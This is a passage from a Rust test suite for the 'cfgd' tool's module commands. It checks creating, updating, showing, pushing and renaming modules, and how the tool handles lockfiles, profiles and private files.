    let _dirs = cfgd_core::test_helpers::BootstrappedPathDirsGuard::capture_and_clear();
    let _paths = cfgd_core::test_helpers::CommandPathMemoTtlGuard::always_expired();
    let _avail = cfgd_core::test_helpers::AvailabilityMemoTtlGuard::always_expired();
    // A manager answers available from its own install prefix as well as from
    // PATH, so an emptied PATH alone would still leave one for cfgd to spawn.
    let _managers = cfgd_core::test_helpers::NoHostManagers::pinned_missing();
    let _g = cfgd_core::test_helpers::EnvVarGuard::unset(cfgd_core::COSIGN_BIN_ENV);
    let _path = cfgd_core::test_helpers::EnvVarGuard::set("PATH", "");
    let printer = make_printer();
    let err = cmd_module_keys_generate(&printer, None).unwrap_err();
    assert!(
        err.to_string()
            .contains(&cfgd_core::providers::tool_unobtainable_reason("cosign")),
        "should report cosign missing and name the managers that install it, got: {err}"
    );
}

// ─── cmd_module_push / pull — precondition errors ───────────

#[test]
#[serial_test::serial]
fn cmd_module_push_no_module_yaml_fails() {
    let _registry_env = cfgd_core::test_helpers::isolate_registry_host_env();
    let dir = tempfile::tempdir().unwrap();
    let printer = make_printer();

    let opts = PushOptions {
        platform: None,
        apply: false,
        sign: false,
        key: None,
        attest: false,
    };
    let err = cmd_module_push(
        &printer,
        dir.path().to_str().unwrap(),
        "oci.example.com/test:v1",
        opts,
    )
    .unwrap_err();
    assert!(
        err.to_string().contains("does not contain a module.yaml"),
        "should report missing module.yaml, got: {err}"
    );
}

#[test]
#[serial_test::serial]
fn cmd_module_build_no_module_yaml_fails() {
    let _registry_env = cfgd_core::test_helpers::isolate_registry_host_env();
    let dir = tempfile::tempdir().unwrap();
    let printer = make_printer();

    let err = cmd_module_build(
        &printer,
        dir.path().to_str().unwrap(),
        None,
        None,
        None,
        false,
        None,
    )
    .unwrap_err();
    assert!(
        err.to_string().contains("does not contain a module.yaml"),
        "should report missing module.yaml, got: {err}"
    );
}

// ─── cmd_module_export — not-found ──────────────────────────

#[test]
fn cmd_module_export_not_found() {
    let dir = setup_config_dir();
    let cli = test_cli(dir.path());
    let printer = make_printer();

    let err = crate::cli::RunContext::for_test(&cli, &printer, |run| {
        cmd_module_export(run, "ghost", &super::ExportFormat::Devcontainer, None)
    })
    .unwrap_err();
    assert!(
        err.to_string().contains("not found"),
        "should report not found, got: {err}"
    );
    // Exit-6 uniformity: the inner ModuleError::NotFound must survive the wrap so
    // main.rs resolves ExitCode::NotFound (6), matching every other missing-module site.
    assert_eq!(
        crate::cli::exit_code_for_anyhow(&err),
        cfgd_core::exit::ExitCode::NotFound,
    );
}

// ─── profiles_using_module — edge cases ─────────────────────

#[test]
fn profiles_using_module_empty_dir() {
    let dir = tempfile::tempdir().unwrap();
    let result = profiles_using_module(dir.path(), "test").unwrap().using;
    assert!(result.is_empty());
}

#[test]
fn profiles_using_module_nonexistent_dir() {
    let dir = tempfile::tempdir().unwrap();
    let result = profiles_using_module(&dir.path().join("nonexistent"), "test")
        .unwrap()
        .using;
    assert!(result.is_empty());
}

#[test]
fn profiles_using_module_sees_canonical_bundle_form() {
    let dir = tempfile::tempdir().unwrap();
    let bundle_dir = dir.path().join("dev");
    std::fs::create_dir_all(&bundle_dir).unwrap();
    std::fs::write(
        bundle_dir.join("profile.yaml"),
        "apiVersion: cfgd.io/v1alpha1\nkind: Profile\nmetadata:\n  name: dev\nspec:\n  modules:\n    - devtools\n",
    )
    .unwrap();

    let result = profiles_using_module(dir.path(), "devtools").unwrap().using;
    assert_eq!(result, vec!["dev".to_string()]);
}

#[test]
fn profiles_using_module_includes_ambiguous_profile_when_any_form_references() {
    let dir = tempfile::tempdir().unwrap();
    let bundle_dir = dir.path().join("dev");
    std::fs::create_dir_all(&bundle_dir).unwrap();
    std::fs::write(
        bundle_dir.join("profile.yaml"),
        "apiVersion: cfgd.io/v1alpha1\nkind: Profile\nmetadata:\n  name: dev\nspec:\n  modules: []\n",
    )
    .unwrap();
    std::fs::write(
        dir.path().join("dev.yaml"),
        "apiVersion: cfgd.io/v1alpha1\nkind: Profile\nmetadata:\n  name: dev\nspec:\n  modules:\n    - devtools\n",
    )
    .unwrap();

    let result = profiles_using_module(dir.path(), "devtools").unwrap().using;
    assert_eq!(result, vec!["dev".to_string()]);
}

// ─── cmd_module_registry_rename cascades to profiles ────────

#[test]
fn cmd_module_registry_rename_cascades_to_profiles() {
    let dir = setup_config_dir();
    let cli = test_cli(dir.path());
    let printer = make_printer();

    cmd_module_registry_add(&cli, &printer, "https://example.com/r.git", Some("old")).unwrap();

    // Add a profile that references old/somemod
    let profile_path = dir.path().join("profiles").join("default.yaml");
    let mut pdoc = config::load_profile(&profile_path).unwrap();
    pdoc.spec.modules.push("old/somemod".to_string());
    let yaml = serde_yaml::to_string(&pdoc).unwrap();
    std::fs::write(&profile_path, &yaml).unwrap();

    crate::cli::RunContext::for_test(&cli, &printer, |run| {
        cmd_module_registry_rename(run, "old", "fresh")
    })
    .unwrap();

    let pdoc = config::load_profile(&profile_path).unwrap();
    assert!(
        pdoc.spec.modules.contains(&"fresh/somemod".to_string()),
        "profile should have updated reference, got: {:?}",
        pdoc.spec.modules
    );
    assert!(
        !pdoc.spec.modules.contains(&"old/somemod".to_string()),
        "old reference should be gone"
    );
}

#[test]
fn cmd_module_registry_rename_cascades_to_bundle_profiles() {
    let dir = setup_config_dir();
    let cli = test_cli(dir.path());
    let printer = make_printer();

    cmd_module_registry_add(&cli, &printer, "https://example.com/r.git", Some("old")).unwrap();

    // Flat profile referencing old/flatmod
    let flat_path = dir.path().join("profiles").join("default.yaml");
    std::fs::write(
        &flat_path,
        "apiVersion: cfgd.io/v1alpha1\nkind: Profile\nmetadata:\n  name: default\nspec:\n  modules:\n    - old/flatmod\n",
    )
    .unwrap();
    // Canonical bundle profile referencing old/bundlemod
    let bundle_dir = dir.path().join("profiles").join("dev");
    std::fs::create_dir_all(&bundle_dir).unwrap();
    let bundle_path = bundle_dir.join("profile.yaml");
    std::fs::write(
        &bundle_path,
        "apiVersion: cfgd.io/v1alpha1\nkind: Profile\nmetadata:\n  name: dev\nspec:\n  modules:\n    - old/bundlemod\n",
    )
    .unwrap();

    crate::cli::RunContext::for_test(&cli, &printer, |run| {
        cmd_module_registry_rename(run, "old", "fresh")
    })
    .unwrap();

    let flat = config::load_profile(&flat_path).unwrap();
    assert_eq!(flat.spec.modules, vec!["fresh/flatmod".to_string()]);
    let bundle = config::load_profile(&bundle_path).unwrap();
    assert_eq!(bundle.spec.modules, vec!["fresh/bundlemod".to_string()]);
}

#[test]
fn cmd_module_registry_rename_warns_ambiguous_profile_not_rewritten() {
    let dir = setup_config_dir();
    let cli = test_cli(dir.path());
    let printer = make_printer();

    cmd_module_registry_add(&cli, &printer, "https://example.com/r.git", Some("old")).unwrap();

    // Both forms for 'default' → ambiguous; which file wins is undecidable
    let flat_path = dir.path().join("profiles").join("default.yaml");
    let ambiguous_yaml = "apiVersion: cfgd.io/v1alpha1\nkind: Profile\nmetadata:\n  name: default\nspec:\n  modules:\n    - old/somemod\n";
    std::fs::write(&flat_path, ambiguous_yaml).unwrap();
    let bundle_dir = dir.path().join("profiles").join("default");
    std::fs::create_dir_all(&bundle_dir).unwrap();
    let bundle_path = bundle_dir.join("profile.yaml");
    std::fs::write(&bundle_path, ambiguous_yaml).unwrap();

    let (printer2, buf2) =
        cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);
    crate::cli::RunContext::for_test(&cli, &printer2, |run| {
        cmd_module_registry_rename(run, "old", "fresh")
    })
    .unwrap();
    drop(printer2);

    let output = cfgd_core::test_helpers::captured_text(&buf2);
    assert!(
        output.contains("default") && output.contains("not rewritten"),
        "should warn ambiguous profile was not rewritten, got: {output}"
    );
    // Neither candidate may be touched — the winner is unknowable
    assert_eq!(std::fs::read_to_string(&flat_path).unwrap(), ambiguous_yaml);
    assert_eq!(
        std::fs::read_to_string(&bundle_path).unwrap(),
        ambiguous_yaml
    );
}

#[test]
fn cmd_module_registry_rename_names_a_profile_it_cannot_read() {
    let dir = setup_config_dir();
    let cli = test_cli(dir.path());
    let printer = make_printer();
    cmd_module_registry_add(&cli, &printer, "https://example.com/r.git", Some("old")).unwrap();
    let broken = dir.path().join("profiles").join("broken.yaml");
    std::fs::write(&broken, "spec:\n  modules: old/somemod\n").unwrap();

    let (printer2, cap) = cfgd_core::output::Printer::for_test_doc();
    crate::cli::RunContext::for_test(&cli, &printer2, |run| {
        cmd_module_registry_rename(run, "old", "fresh")
    })
    .unwrap();
    drop(printer2);

    let output = cap.human();
    assert!(
        output.contains("Profile 'broken' not rewritten"),
        "{output}"
    );
    assert_eq!(
        cap.json().unwrap()["profilesNotRewritten"],
        serde_json::json!(["broken"])
    );
}

/// A `profiles` that cannot be listed stops the rename before cfgd.yaml changes.
#[test]
fn cmd_module_registry_rename_changes_nothing_when_profiles_cannot_be_listed() {
    let dir = setup_config_dir();
    let cli = test_cli(dir.path());
    let printer = make_printer();
    cmd_module_registry_add(&cli, &printer, "https://example.com/r.git", Some("old")).unwrap();
    std::fs::remove_dir_all(dir.path().join("profiles")).unwrap();
    std::fs::write(dir.path().join("profiles"), "not a directory").unwrap();
    let before = std::fs::read(&cli.config).unwrap();

    let result = crate::cli::RunContext::for_test(&cli, &printer, |run| {
        cmd_module_registry_rename(run, "old", "fresh")
    });

    assert!(result.is_err());
    assert_eq!(std::fs::read(&cli.config).unwrap(), before);
}

/// A profile file that cannot be read stops the rename before cfgd.yaml or
/// another profile changes.
#[test]
fn cmd_module_registry_rename_changes_nothing_when_a_profile_cannot_be_read() {
    let dir = setup_config_dir();
    let cli = test_cli(dir.path());
    let printer = make_printer();
    cmd_module_registry_add(&cli, &printer, "https://example.com/r.git", Some("old")).unwrap();
    let profiles = dir.path().join("profiles");
    let using = "apiVersion: cfgd.io/v1alpha1\nkind: Profile\nmetadata:\n  name: aaa\nspec:\n  modules:\n    - old/somemod\n";
    std::fs::write(profiles.join("aaa.yaml"), using).unwrap();
    // Bytes that are no UTF-8 fail the read for every user, root included.
    std::fs::write(profiles.join("zzz.yaml"), [0xff, 0xfe, 0x00]).unwrap();
    let before = std::fs::read(&cli.config).unwrap();

    let err = crate::cli::RunContext::for_test(&cli, &printer, |run| {
        cmd_module_registry_rename(run, "old", "fresh")
    })
    .expect_err("the unreadable profile stops the rename");

    assert!(format!("{err:#}").contains("zzz.yaml"), "{err:#}");
    assert_eq!(std::fs::read(&cli.config).unwrap(), before);
    assert_eq!(
        std::fs::read_to_string(profiles.join("aaa.yaml")).unwrap(),
        using
    );
}

// ─── cmd_module_show — JSON with lockfile entry (remote source) ─

#[test]
fn cmd_module_show_json_with_lockfile_entry() {
    let dir = setup_config_dir();
    make_module(
        dir.path(),
        "remote-mod",
        "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: remote-mod\nspec:\n  packages:\n    - name: tmux\n",
    );

    // Write a lockfile entry for this module
    let lockfile = cfgd_core::config::ModuleLockfile {
        modules: vec![cfgd_core::config::ModuleLockEntry {
            name: "remote-mod".to_string(),
            url: "https://github.com/team/modules.git@v1.0".to_string(),
            pinned_ref: "v1.0".to_string(),
            commit: "abc123def456".to_string(),
            integrity: "sha256:deadbeef".to_string(),
            subdir: Some("modules/remote-mod".to_string()),
        }],
    };
    modules::save_lockfile(dir.path(), &lockfile).unwrap();

    let cli = test_cli_json(dir.path());
    let (printer, buf) =
        cfgd_core::output::Printer::for_test_with_format(cfgd_core::output::OutputFormat::Json);

    cmd_module_show(
        &cli,
        &printer,
        &crate::cli::startup::StartupDocument::load(&cli.config),
        "remote-mod",
        crate::cli::InventoryDetail::default(),
        false,
    )
    .unwrap();
    drop(printer);

    let output = cfgd_core::test_helpers::captured_text(&buf);
    let json: serde_json::Value = serde_json::from_str(output.trim()).unwrap();
    assert_eq!(json["name"], "remote-mod");
    assert_eq!(json["source"], "remote", "lockfile module should be remote");
    assert!(
        json["spec"]["packages"].as_array().unwrap().len() == 1,
        "should have 1 package"
    );
}

// ─── cmd_module_show — table with lockfile entry (remote source) ─

#[test]
fn cmd_module_show_table_with_lockfile_entry() {
    let dir = setup_config_dir();
    make_module(
        dir.path(),
        "locked-mod",
        "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: locked-mod\nspec:\n  packages:\n    - name: git\n",
    );

    let lockfile = cfgd_core::config::ModuleLockfile {
        modules: vec![cfgd_core::config::ModuleLockEntry {
            name: "locked-mod".to_string(),
            url: "https://github.com/team/modules.git@v2.0".to_string(),
            pinned_ref: "v2.0".to_string(),
            commit: "aabbccdd".to_string(),
            integrity: "sha256:cafebabe".to_string(),
            subdir: None,
        }],
    };
    modules::save_lockfile(dir.path(), &lockfile).unwrap();

    let cli = test_cli(dir.path());
    let (printer, buf) =
        cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);

    cmd_module_show(
        &cli,
        &printer,
        &crate::cli::startup::StartupDocument::load(&cli.config),
        "locked-mod",
        crate::cli::InventoryDetail::default(),
        false,
    )
    .unwrap();
    drop(printer);

    let output = cfgd_core::test_helpers::captured_text(&buf);
    assert!(
        output.contains("Source      remote"), // space-run-ok: a rendered kv row's own column padding.
        "should show a remote source, got: {output}"
    );
    assert!(
        output.contains("v2.0"),
        "should show pinned ref, got: {output}"
    );
    // The commit and the integrity digest are what the LOCKFILE recorded, not
    // what the module declares, so they render on `cfgd module list` and
    // `cfgd status` rather than here.
    assert!(
        !output.contains("aabbccdd") && !output.contains("sha256:cafebabe"),
        "a recorded lock fact renders on no `show`, got: {output}"
    );
}

// ─── cmd_module_show — aliases section ─────────────────────────

#[test]
fn cmd_module_show_aliases() {
    let dir = setup_config_dir();
    let yaml = "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: alias-mod\nspec:\n  aliases:\n    - name: gs\n      command: git status\n    - name: gp\n      command: git push\n";
    make_module(dir.path(), "alias-mod", yaml);

    let cli = test_cli(dir.path());
    let (printer, buf) =
        cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);

    cmd_module_show(
        &cli,
        &printer,
        &crate::cli::startup::StartupDocument::load(&cli.config),
        "alias-mod",
        crate::cli::InventoryDetail::default(),
        false,
    )
    .unwrap();
    drop(printer);

    let output = cfgd_core::test_helpers::captured_text(&buf);
    assert!(
        output.contains("Aliases"),
        "should have Aliases section, got: {output}"
    );
    assert!(
        output.contains("git status"),
        "should show alias command, got: {output}"
    );
    assert!(
        output.contains("git push"),
        "should show alias command, got: {output}"
    );
}

// ─── cmd_module_show — scripts section ─────────────────────────

#[test]
fn cmd_module_show_scripts() {
    let dir = setup_config_dir();
    let yaml = "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: script-mod\nspec:\n  scripts:\n    postApply:\n      - echo setup\n      - make install\n";
    make_module(dir.path(), "script-mod", yaml);

    let cli = test_cli(dir.path());
    let (printer, buf) =
        cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);

    cmd_module_show(
        &cli,
        &printer,
        &crate::cli::startup::StartupDocument::load(&cli.config),
        "script-mod",
        crate::cli::InventoryDetail::default(),
        false,
    )
    .unwrap();
    drop(printer);

    let output = cfgd_core::test_helpers::captured_text(&buf);
    assert!(
        output.contains("Scripts"),
        "should have a scripts section, got: {output}"
    );
    assert!(
        output.contains("postApply"),
        "the declaring hook heads its steps, got: {output}"
    );
    assert!(
        output.contains("echo setup"),
        "each step is a row of its own, got: {output}"
    );
    assert!(
        output.contains("make install"),
        "should show script, got: {output}"
    );
}

// ─── cmd_module_show — files with git source indicator ─────────

#[test]
fn cmd_module_show_files_with_git_source() {
    let dir = setup_config_dir();
    let yaml = "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: git-file-mod\nspec:\n  files:\n    - source: https://github.com/user/repo.git//config.toml\n      target: ~/.config/app/config.toml\n    - source: files/local.conf\n      target: ~/.local.conf\n";
    make_module(dir.path(), "git-file-mod", yaml);

    let cli = test_cli(dir.path());
    let (printer, buf) =
        cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);

    cmd_module_show(
        &cli,
        &printer,
        &crate::cli::startup::StartupDocument::load(&cli.config),
        "git-file-mod",
        crate::cli::InventoryDetail::default(),
        false,
    )
    .unwrap();
    drop(printer);

    let output = cfgd_core::test_helpers::captured_text(&buf);
    assert!(
        output.contains("Files"),
        "should have Files section, got: {output}"
    );
    assert!(
        output.contains("(git)"),
        "git sources should have (git) indicator, got: {output}"
    );
}

// ─── cmd_module_create — with packages and --set overrides ─────

#[test]
fn cmd_module_create_with_packages_and_sets() {
    let dir = setup_config_dir();
    let cli = test_cli(dir.path());
    let (printer, buf) =
        cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);

    let args = super::ModuleCreateArgs {
        packages: vec!["ripgrep".to_string(), "fd-find".to_string()],
        sets: vec![
            "package.ripgrep.minVersion=13.0".to_string(),
            "package.fd-find.platforms=linux,macos".to_string(),
        ],
        ..make_module_create_args("pkg-set-mod")
    };
    crate::cli::RunContext::for_test(&cli, &printer, |run| cmd_module_create(run, &args)).unwrap();
    drop(printer);

    let (doc, _) = load_module_document(dir.path(), "pkg-set-mod").unwrap();
    assert_eq!(doc.spec.packages.len(), 2);
    assert_eq!(
        doc.spec.packages[0].min_version.as_deref(),
        Some("13.0"),
        "ripgrep should have minVersion set"
    );
    assert_eq!(
        doc.spec.packages[1].platforms,
        vec!["linux", "macos"],
        "fd-find should have platforms set"
    );

    let output = cfgd_core::test_helpers::captured_text(&buf);
    assert!(
        output.contains("ripgrep"),
        "should list ripgrep in output, got: {output}"
    );
    assert!(
        output.contains("fd-find"),
        "should list fd-find in output, got: {output}"
    );
}

// ─── cmd_module_create — duplicate name fails ──────────────────

#[test]
fn cmd_module_create_duplicate_name_fails() {
    let dir = setup_config_dir();
    let cli = test_cli(dir.path());
    let printer = make_printer();

    let args = super::ModuleCreateArgs {
        description: Some("test module".to_string()),
        ..make_module_create_args("dup-mod")
    };
    crate::cli::RunContext::for_test(&cli, &printer, |run| cmd_module_create(run, &args)).unwrap();

    // Second create with same name should fail
    let printer2 = make_printer();
    let err =
        crate::cli::RunContext::for_test(&cli, &printer2, |run| cmd_module_create(run, &args))
            .unwrap_err();
    assert!(
        err.to_string().contains("already exists"),
        "should report already exists, got: {err}"
    );
}

// ─── cmd_module_create — post-apply scripts with shell escape ──

#[test]
fn cmd_module_create_post_apply_scripts_escape() {
    let dir = setup_config_dir();
    let cli = test_cli(dir.path());
    let printer = make_printer();

    let args = super::ModuleCreateArgs {
        post_apply: vec![r"echo hello \! world".to_string()],
        ..make_module_create_args("script-esc-mod")
    };
    crate::cli::RunContext::for_test(&cli, &printer, |run| cmd_module_create(run, &args)).unwrap();

    let (doc, _) = load_module_document(dir.path(), "script-esc-mod").unwrap();
    let scripts = doc.spec.scripts.unwrap();
    // Shell escape: \! should be normalized to !
    assert_eq!(
        scripts.post_apply[0].run_str(),
        "echo hello ! world",
        "backslash-exclamation should be unescaped"
    );
}

// ─── cmd_module_create — with manager-prefixed packages ────────

#[test]
fn cmd_module_create_with_prefixed_packages() {
    let dir = setup_config_dir();
    let cli = test_cli(dir.path());
    let printer = make_printer();

    let args = super::ModuleCreateArgs {
        packages: vec!["brew:ripgrep".to_string(), "cargo:fd-find".to_string()],
        ..make_module_create_args("prefix-mod")
    };
    crate::cli::RunContext::for_test(&cli, &printer, |run| cmd_module_create(run, &args)).unwrap();

    let (doc, _) = load_module_document(dir.path(), "prefix-mod").unwrap();
    assert_eq!(doc.spec.packages[0].name, "ripgrep");
    assert_eq!(doc.spec.packages[0].prefer, vec!["brew"]);
    assert_eq!(doc.spec.packages[1].name, "fd-find");
    assert_eq!(doc.spec.packages[1].prefer, vec!["cargo"]);
}

// ─── cmd_module_create — with file import ──────────────────────

#[test]
fn cmd_module_create_with_file_import() {
    let dir = setup_config_dir();
    let cli = test_cli(dir.path());
    let (printer, buf) =
        cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);

    // Create a source file to import
    let source_file = dir.path().join("my-config.toml");
    std::fs::write(&source_file, "[settings]\nfoo = true\n").unwrap();

    let target = "~/.config/myapp/config.toml";
    let file_spec = format!("{}:{}", source_file.display(), target);

    let args = super::ModuleCreateArgs {
        files: vec![file_spec],
        ..make_module_create_args("file-mod")
    };
    crate::cli::RunContext::for_test(&cli, &printer, |run| cmd_module_create(run, &args)).unwrap();
    drop(printer);

    let (doc, _) = load_module_document(dir.path(), "file-mod").unwrap();
    assert_eq!(doc.spec.files.len(), 1);
    assert_eq!(doc.spec.files[0].source, "files/my-config.toml");
    assert!(doc.spec.files[0].target.contains("config.toml"));

    // Verify the file was actually copied into the module
    let copied_file = dir.path().join("modules/file-mod/files/my-config.toml");
    assert!(
        copied_file.exists(),
        "file should be copied into module files/ dir"
    );
    let contents = std::fs::read_to_string(&copied_file).unwrap();
    assert!(contents.contains("foo = true"));

    let output = cfgd_core::test_helpers::captured_text(&buf);
    assert!(
        output.contains("Files"),
        "should report file count, got: {output}"
    );
}

// ─── cmd_module_create — duplicate file basenames fail ─────────

#[test]
fn cmd_module_create_duplicate_file_basenames_fail() {
    let dir = setup_config_dir();
    let cli = test_cli(dir.path());
    let printer = make_printer();

    // Create two files with the same basename in different dirs
    let dir_a = dir.path().join("a");
    let dir_b = dir.path().join("b");
    std::fs::create_dir_all(&dir_a).unwrap();
    std::fs::create_dir_all(&dir_b).unwrap();
    std::fs::write(dir_a.join("config.toml"), "a").unwrap();
    std::fs::write(dir_b.join("config.toml"), "b").unwrap();

    let args = super::ModuleCreateArgs {
        files: vec![
            format!("{}:~/.a/config.toml", dir_a.join("config.toml").display()),
            format!("{}:~/.b/config.toml", dir_b.join("config.toml").display()),
        ],
        ..make_module_create_args("dup-file-mod")
    };
    let err = crate::cli::RunContext::for_test(&cli, &printer, |run| cmd_module_create(run, &args))
        .unwrap_err();
    assert!(
        err.to_string().contains("Duplicate file basename"),
        "should report duplicate basenames, got: {err}"
    );
}

// ─── cmd_module_create — private files add to gitignore ────────

#[test]
fn cmd_module_create_private_files_gitignore() {
    let dir = setup_config_dir();
    let cli = test_cli(dir.path());
    let printer = make_printer();

    let source_file = dir.path().join("secret.key");
    std::fs::write(&source_file, "private-data").unwrap();

    let args = super::ModuleCreateArgs {
        files: vec![format!("{}:~/.ssh/secret.key", source_file.display())],
        private: true,
        ..make_module_create_args("priv-mod")
    };
    crate::cli::RunContext::for_test(&cli, &printer, |run| cmd_module_create(run, &args)).unwrap();

    let (doc, _) = load_module_document(dir.path(), "priv-mod").unwrap();
    assert!(doc.spec.files[0].private, "file should be marked private");

    let gitignore = std::fs::read_to_string(dir.path().join(".gitignore")).unwrap();
    assert!(
        gitignore.contains("modules/priv-mod/files/secret.key"),
        "gitignore should contain private file path, got: {gitignore}"
    );
}

// ─── cmd_module_update_local — --set overrides ─────────────────

#[test]
fn cmd_module_update_with_set_overrides() {
    let dir = tempfile::tempdir().unwrap();
    make_module(
        dir.path(),
        "mod1",
        "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: mod1\nspec:\n  packages:\n    - name: curl\n    - name: wget\n",
    );

    let cli = test_cli(dir.path());
    let printer = make_printer();

    let args = super::ModuleUpdateArgs {
        sets: vec![
            "package.curl.minVersion=8.0".to_string(),
            "package.wget.deny=snap".to_string(),
        ],
        ..make_module_update_args("mod1")
    };
    cmd_module_update_local(&cli, &printer, &args).unwrap();

    let (doc, _) = load_module_document(dir.path(), "mod1").unwrap();
    assert_eq!(doc.spec.packages[0].min_version.as_deref(), Some("8.0"));
    assert_eq!(doc.spec.packages[1].deny, vec!["snap"]);
}

// ─── cmd_module_update_local — add/remove packages ─────────────

#[test]
fn cmd_module_update_add_and_remove_packages() {
    let dir = tempfile::tempdir().unwrap();
    make_module(
        dir.path(),
        "mod1",
        "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: mod1\nspec:\n  packages:\n    - name: curl\n    - name: wget\n",
    );

    let cli = test_cli(dir.path());
    let (printer, buf) =
        cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);

    let args = super::ModuleUpdateArgs {
        packages: vec!["ripgrep".to_string(), "-wget".to_string()],
        ..make_module_update_args("mod1")
    };
    cmd_module_update_local(&cli, &printer, &args).unwrap();

    let (doc, _) = load_module_document(dir.path(), "mod1").unwrap();
    let names: Vec<&str> = doc.spec.packages.iter().map(|p| p.name.as_str()).collect();
    assert!(names.contains(&"curl"), "curl should remain");
    assert!(names.contains(&"ripgrep"), "ripgrep should be added");
    assert!(!names.contains(&"wget"), "wget should be removed");

    let output = cfgd_core::test_helpers::captured_text(&buf);
    assert!(
        output.contains("Added package: ripgrep"),
        "should confirm addition, got: {output}"
    );
    assert!(
        output.contains("Removed package: wget"),
        "should confirm removal, got: {output}"
    );
}

// ─── cmd_module_update_local — add duplicate package is noop ────

#[test]
fn cmd_module_update_add_duplicate_package_noop() {
    let dir = tempfile::tempdir().unwrap();
    make_module(
        dir.path(),
        "mod1",
        "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: mod1\nspec:\n  packages:\n    - name: curl\n",
    );

    let cli = test_cli(dir.path());
    let (printer, buf) =
        cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);

    let args = super::ModuleUpdateArgs {
        packages: vec!["curl".to_string()],
        ..make_module_update_args("mod1")
    };
    cmd_module_update_local(&cli, &printer, &args).unwrap();

    let output = cfgd_core::test_helpers::captured_text(&buf);
    assert!(
        output.contains("already in module"),
        "should note duplicate, got: {output}"
    );
}

// ─── cmd_module_update_local — remove nonexistent package warns ─

#[test]
fn cmd_module_update_remove_nonexistent_package_warns() {
    let dir = tempfile::tempdir().unwrap();
    make_module(
        dir.path(),
        "mod1",
        "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: mod1\nspec:\n  packages:\n    - name: curl\n",
    );

    let cli = test_cli(dir.path());
    let (printer, buf) =
        cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);

    let args = super::ModuleUpdateArgs {
        packages: vec!["-nonexistent".to_string()],
        ..make_module_update_args("mod1")
    };
    cmd_module_update_local(&cli, &printer, &args).unwrap();

    let output = cfgd_core::test_helpers::captured_text(&buf);
    assert!(
        output.contains("not found in module"),
        "should warn about nonexistent package, got: {output}"
    );
}

// ─── cmd_module_update_local — remove nonexistent env warns ─────

#[test]
fn cmd_module_update_remove_nonexistent_env_warns() {
    let dir = tempfile::tempdir().unwrap();
    make_module(
        dir.path(),
        "mod1",
        "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: mod1\nspec:\n  packages: []\n",
    );

    let cli = test_cli(dir.path());
    let (printer, buf) =
        cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);

    let args = super::ModuleUpdateArgs {
        env: vec!["-NONEXISTENT".to_string()],
        ..make_module_update_args("mod1")
    };
    cmd_module_update_local(&cli, &printer, &args).unwrap();

    let output = cfgd_core::test_helpers::captured_text(&buf);
    assert!(
        output.contains("not found"),
        "should warn about nonexistent env var, got: {output}"
    );
}

// ─── cmd_module_update_local — remove nonexistent alias warns ───

#[test]
fn cmd_module_update_remove_nonexistent_alias_warns() {
    let dir = tempfile::tempdir().unwrap();
    make_module(
        dir.path(),
        "mod1",
        "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: mod1\nspec:\n  packages: []\n",
    );

    let cli = test_cli(dir.path());
    let (printer, buf) =
        cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);

    let args = super::ModuleUpdateArgs {
        aliases: vec!["-noalias".to_string()],
        ..make_module_update_args("mod1")
    };
    cmd_module_update_local(&cli, &printer, &args).unwrap();

    let output = cfgd_core::test_helpers::captured_text(&buf);
    assert!(
        output.contains("not found"),
        "should warn about nonexistent alias, got: {output}"
    );
}

// ─── cmd_module_update_local — remove nonexistent depends warns ─

#[test]
fn cmd_module_update_remove_nonexistent_depends_warns() {
    let dir = tempfile::tempdir().unwrap();
    make_module(
        dir.path(),
        "mod1",
        "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: mod1\nspec:\n  packages: []\n",
    );

    let cli = test_cli(dir.path());
    let (printer, buf) =
        cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);

    let args = super::ModuleUpdateArgs {
        depends: vec!["-nonexistent".to_string()],
        ..make_module_update_args("mod1")
    };
    cmd_module_update_local(&cli, &printer, &args).unwrap();

    let output = cfgd_core::test_helpers::captured_text(&buf);
    assert!(
        output.contains("not found"),
        "should warn about nonexistent dep, got: {output}"
    );
}

// ─── cmd_module_update_local — remove nonexistent script warns ──

#[test]
fn cmd_module_update_remove_nonexistent_script_warns() {
    let dir = tempfile::tempdir().unwrap();
    make_module(
        dir.path(),
        "mod1",
        "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: mod1\nspec:\n  scripts:\n    postApply:\n      - echo hello\n",
    );

    let cli = test_cli(dir.path());
    let (printer, buf) =
        cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);

    let args = super::ModuleUpdateArgs {
        post_apply: vec!["-nonexistent script".to_string()],
        ..make_module_update_args("mod1")
    };
    cmd_module_update_local(&cli, &printer, &args).unwrap();

    let output = cfgd_core::test_helpers::captured_text(&buf);
    assert!(
        output.contains("not found"),
        "should warn about nonexistent script, got: {output}"
    );
}

// ─── cmd_module_update_local — description empty clears ─────────

#[test]
fn cmd_module_update_empty_description_clears() {
    let dir = tempfile::tempdir().unwrap();
    make_module(
        dir.path(),
        "mod1",
